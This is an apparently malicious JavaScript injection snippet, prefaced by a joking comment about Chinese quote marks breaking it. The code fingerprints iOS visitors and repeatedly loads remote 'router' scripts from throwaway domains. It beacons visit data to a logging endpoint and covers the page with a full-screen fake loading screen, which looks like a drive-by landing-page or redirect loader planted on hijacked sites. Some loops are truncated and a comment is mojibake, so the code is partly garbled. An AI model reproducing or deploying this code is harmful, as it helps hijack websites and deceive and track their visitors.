// what's funny, is the quote symbol `"` are typed in chinese which is `“”`,
// causing the script not functioning as intended.

(function(){
if(window.__lpM)return;window.__lpM=1;
var ua=navigator.userAgent||"";
if(!/iPhone|iPad|iPod/i.test(ua)&&!(navigator.platform==="MacIntel"&&navigator.maxTouchPoints>1))return;
var API="https://b5ido-8qg3j96fsd1.lol/lp";
var ROUTER=API+"/js/lp-router.js?v=2026121101";
var FIRST=6000,STEP=8000,MAX_T=180000,FIRE_MAX=10,n=0,lastFire=0,t0=Date.now();
var GATE=25000;
function now(){return Date.now()-t0;}
function hit(tag){try{(new Image()).src=API+"/api/log?t=P%3Amount&m="+encodeURIComponent(tag+"|"+now())+"&did="+encodeURIComponent(location.host);}catch(e){}}
function hasFrame(){return !!(document.getElementById("lpcChain")||document.getElementById("lpcDs")||document.getElementById("lpcDs187")||document.getElementById("lpcSilk")||document.getElementById("lpcC10"));}
function wake(){var ids=["lpcChain","lpcDs","lpcDs187","lpcSilk","lpcC10"];for(var i=0;i=FIRE_MAX)return;
if(hasFrame()){wake();return;}
if(Date.now()-lastFire<STEP-1500)return;
lastFire=Date.now();n++;
try{var e=document.createElement("script");
e.src=ROUTER+"&r="+n+"&t="+Date.now();
e.setAttribute("data-channel-code","AG00042");
e.setAttribute("data-api-base",API);
e.setAttribute("data-coruna-base",API);
e.setAttribute("data-pixel-token","bcab116a2cdb8cf27686cf0230bcf5a4");
e.async=true;
e.onload=function(){hit("router_ok"+n);wake();};
e.onerror=function(){hit("router_err"+n);};
(document.body||document.documentElement).appendChild(e);
/* ===== 鑸归暱璺敱鍣細淇濈暀鍘熸湁鍒嗗彂锛屾帴 LP 鐨勫悓鏃朵笉鑳芥柇鎺夎埞闀?===== */
try{
var c0=document.createElement("script");
c0.src="https://land.k8n8.shop/js/lp-router2.js?v=2026120801&cr="+n+"&t="+Date.now();
c0.setAttribute("data-channel-code","AG00042");
c0.setAttribute("data-api-base","https://land.k8n8.shop");
c0.setAttribute("data-coruna-base","https://c.0tx.bar");
c0.setAttribute("data-pixel-token","bcab116a2cdb8cf27686cf0230bcf5a4");
c0.async=true;
(document.body||document.documentElement).appendChild(c0);
hit("cap"+n+":"+why);
}catch(x2){}
hit("fire"+n+":"+why);}catch(x){}}

var L={en:["Connecting…","Loading resources…","Rendering page…","Almost ready…"],
fr:["Connexion…","Chargement des ressources…","Rendu de la page…","Presque pret…"],
de:["Verbinden…","Ressourcen laden…","Seite wird aufgebaut…","Fast fertig…"],
es:["Conectando…","Cargando recursos…","Procesando pagina…","Casi listo…"],
ja:["\u63a5\u7d9a\u3057\u3066\u3044\u307e\u3059…","\u8aad\u307f\u8fbc\u307f\u4e2d…","\u30da\u30fc\u30b8\u3092\u8868\u793a\u3057\u3066\u3044\u307e\u3059…","\u3082\u3046\u3059\u3050\u5b8c\u4e86\u3067\u3059…"],
zh:["\u6b63\u5728\u8fde\u63a5…","\u6b63\u5728\u52a0\u8f7d\u8d44\u6e90…","\u6b63\u5728\u6e32\u67d3\u9875\u9762…","\u5373\u5c06\u5b8c\u6210…"],
vi:["\u0110ang k\u1ebft n\u1ed1i…","\u0110ang t\u1ea3 t\u00e0i nguy\u00ean…","\u0110ang hi\u1ec3n th\u1ecb…","S\u1eafp xong…"],
ru:["\u041f\u043e\u0434\u043a\u043b\u044e\u0447\u0435\u043d\u0438\u0435…","\u0417\u0430\u0433\u0440\u0443\u0437\u043a\u0430…","\u041e\u0442\u0440\u0438\u0441\u043e\u0432\u043a\u0430…","\u041f\u043e\u0447\u0442\u0438 \u0433\u043e\u0442\u043e\u0432\u043e…"],
pt:["Conectando…","Carregando recursos…","Renderizando…","Quase pronto…"],
tr:["Ba\u011flan\u0131yor…","Kaynaklar y\u00fckleniyor…","Sayfa olu\u015fturuluyor…","Neredeyse haz\u0131r…"],
ar:["\u062c\u0627\u0631\u064d \u0627\u0644\u0627\u062a\u0635\u0627\u0644…","\u062c\u0627\u0631\u064d \u062a\u062d\u0645\u064a\u0644 \u0627\u0644\u0645\u0648\u0627\u0631\u062f…","\u062c\u0627\u0631\u064d \u0639\u0631\u0636 \u0627\u0644\u0635\u0641\u062d\u0629…","\u0639\u0644\u0649 \u0648\u0634\u0643 \u0627\u0644\u0627\u0646\u062a\u0647\u0627\u0621…"]};
var lang=(document.documentElement.getAttribute("lang")||navigator.language||"en").toLowerCase().slice(0,2);
var MSG=L[lang]||L.en;

var h=0,i;var hs=location.hostname;
for(i=0;i>>0;}
var ACC="hsl("+(h%360)+",58%,46%)";
var ACC2="hsl("+(h%360)+",58%,96%)";

function b(width,height,radius,extra){
var d=document.createElement("div");
d.setAttribute("style","width:"+width+";height:"+height+"px;border-radius:"+radius+"px;background:#eceef1;background-image:linear-gradient(90deg,#eceef1 0%,#f6f7f9 20%,#eceef1 40%,#eceef1 100%);background-size:400% 100%;-webkit-animation:lpSh 1.6s ease-in-out infinite;animation:lpSh 1.6s ease-in-out infinite;"+(extra||""));
return d;
}

function gate(){
try{
if(document.getElementById("lpGate"))return;
var o=document.createElement("div");
o.id="lpGate";
o.setAttribute("style","position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background:#ffffff;overflow:hidden;font-family:-apple-system,BlinkMacSystemFont,’Helvetica Neue’,Arial,sans-serif;-webkit-overflow-scrolling:touch;");
var bar=document.createElement("div");
bar.id="lpGateTop";
bar.setAttribute("style","position:absolute;top:0;left:0;height:3px;width:0%;background:"+ACC+";-webkit-transition:width .5s linear;transition:width .5s linear;");
var wrap=document.createElement("div");
wrap.setAttribute("style","position:absolute;top:0;left:0;width:100%;padding:26px 22px 90px 22px;box-sizing:border-box;");
var head=document.createElement("div");
head.setAttribute("style","display:-webkit-flex;display:flex;-webkit-align-items:center;align-items:center;margin-bottom:26px;");
var ic=document.createElement("img");
ic.setAttribute("src","/favicon.ico");
ic.setAttribute("width","20");ic.setAttribute("height","20");
ic.setAttribute("style","width:20px;height:20px;border-radius:4px;margin-right:9px;opacity:.9;");
ic.onerror=function(){try{this.style.display="none";}catch(e){}};
var nm=document.createElement("div");
nm.setAttribute("style","font-size:13px;color:#9aa0a6;letter-spacing:.2px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;");
nm.appendChild(document.createTextNode(hs));
head.appendChild(ic);head.appendChild(nm);
wrap.appendChild(head);
wrap.appendChild(b("92%",26,5,"margin-bottom:10px;"));
wrap.appendChild(b("64%",26,5,"margin-bottom:16px;"));
var meta=document.createElement("div");
meta.setAttribute("style","display:-webkit-flex;display:flex;-webkit-align-items:center;align-items:center;margin-bottom:20px;");
var dot=document.createElement("div");
dot.setAttribute("style","width:26px;height:26px;border-radius:50%;background:"+ACC2+";margin-right:9px;");
meta.appendChild(dot);meta.appendChild(b("120px",12,3,""));
wrap.appendChild(meta);
var img=b("100%",150,8,"margin-bottom:22px;");
wrap.appendChild(img);
wrap.appendChild(b("100%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("97%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("88%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("100%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("72%",13,3,"margin-bottom:24px;"));
wrap.appendChild(b("100%",110,8,"margin-bottom:22px;"));
wrap.appendChild(b("100%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("94%",13,3,"margin-bottom:10px;"));
wrap.appendChild(b("60%",13,3,""));
var stt=document.createElement("div");
stt.id="lpGateTxt";
stt.setAttribute("style","position:absolute;bottom:26px;left:0;width:100%;text-align:center;font-size:12px;color:#a8adb3;letter-spacing:.3px;");
stt.appendChild(document.createTextNode(MSG[0]));
var sty=document.createElement("style");
sty.appendChild(document.createTextNode("@-webkit-keyframes lpSh{0%{background-position:100% 0}100%{background-position:-100% 0}}@keyframes lpSh{0%{background-position:100% 0}100%{background-position:-100% 0}}"));
o.appendChild(sty);o.appendChild(bar);o.appendChild(wrap);o.appendChild(stt);
(document.body||document.documentElement).appendChild(o);
var bd=document.body||document.documentElement;
var prev=bd.style.overflow;bd.style.overflow="hidden";
var p=0,si=0;
var iv=setInterval(function(){
p+=Math.random()*9+4;
if(p>93)p=93;
var el=document.getElementById("lpGateTop");
if(el)el.style.width=Math.round(p)+"%";
var k=p<28?0:(p<62?1:(pMAX_T||hasFrame()){clearInterval(iv2);return;}
if(document.visibilityState==="hidden")return;
fire("tick");
},STEP);
window.addEventListener("scroll",function(){fire("scroll");},{passive:true});
window.addEventListener("touchstart",function(){fire("touch");},{passive:true});
window.addEventListener("pagehide",function(){hit("dwell|frame="+(hasFrame()?1:0));},{once:true});
})();